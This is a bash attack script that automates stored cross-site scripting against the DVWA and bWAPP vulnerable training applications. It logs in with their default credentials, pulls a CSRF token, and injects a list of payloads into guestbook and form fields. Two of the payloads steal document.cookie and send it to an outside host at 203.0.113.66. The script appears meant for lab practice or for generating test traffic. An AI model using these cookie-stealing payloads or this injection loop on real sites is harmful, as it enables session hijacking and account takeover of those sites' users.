#!/usr/bin/env bash
# XSS-Stored — DVWA /vulnerabilities/xss_s/ + bWAPP xss_stored_1.php + xss_stored_2.php
TARGET=${1:-192.0.2.141}

echo "[XSS-Stored] === DVWA stored XSS ==="
DVWA_PORT=8081
# Get login cookies
curl -s -c /tmp/dvwa_xss.txt -b "security=low" \
  -X POST "http://$TARGET:$DVWA_PORT/dvwa/login.php" \
  -d "username=admin&password=password&Login=Login" -o /dev/null
# Read CSRF token
TOKEN=$(curl -s -b /tmp/dvwa_xss.txt -b "security=low" \
  "http://$TARGET:$DVWA_PORT/dvwa/vulnerabilities/xss_s/" | \
  grep -o 'name="user_token" value="[^"]*"' | grep -o '"[^"]*"$' | tr -d '"')

PAYLOADS=(
  "<script>alert('xss-stored')</script>"
  "<img src=x onerror=alert('img-xss')>"
  "<svg onload=alert('svg-xss')>"
  "<script>fetch('http://203.0.113.66/steal?c='+document.cookie)</script>"
  "<script>document.location='http://203.0.113.66/?c='+btoa(document.cookie)</script>"
)
for p in "${PAYLOADS[@]}"; do
  curl -s -b /tmp/dvwa_xss.txt -b "security=low" -o /dev/null \
    -X POST "http://$TARGET:$DVWA_PORT/dvwa/vulnerabilities/xss_s/" \
    -d "txtName=attacker&mtxMessage=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"$p\"))")&btnSign=Sign+Guestbook&user_token=$TOKEN"
  sleep 0.3
done

echo "[XSS-Stored] === bWAPP stored XSS (xss_stored_1.php) ==="
BWAPP_PORT=8082
curl -s -c /tmp/bwapp_xss.txt -X POST "http://$TARGET:$BWAPP_PORT/login.php" \
  -d "login=bee&password=bug&security_level=0&form=submit" -o /dev/null

for p in "${PAYLOADS[@]}"; do
  curl -s -b /tmp/bwapp_xss.txt -b "security_level=0" -o /dev/null \
    -X POST "http://$TARGET:$BWAPP_PORT/xss_stored_1.php" \
    -d "entry=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"$p\"))")&btn_submit=Submit"
  sleep 0.2
done

echo "[XSS-Stored] === bWAPP xss_stored_2.php (cookie-based) ==="
for p in "${PAYLOADS[@]:0:3}"; do
  ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"$p\"))")
  curl -s -b /tmp/bwapp_xss.txt -b "security_level=0" -o /dev/null \
    "http://$TARGET:$BWAPP_PORT/xss_stored_2.php?genre=$ENCODED&form=like"
  sleep 0.2
done

echo "[XSS-Stored] Complete"
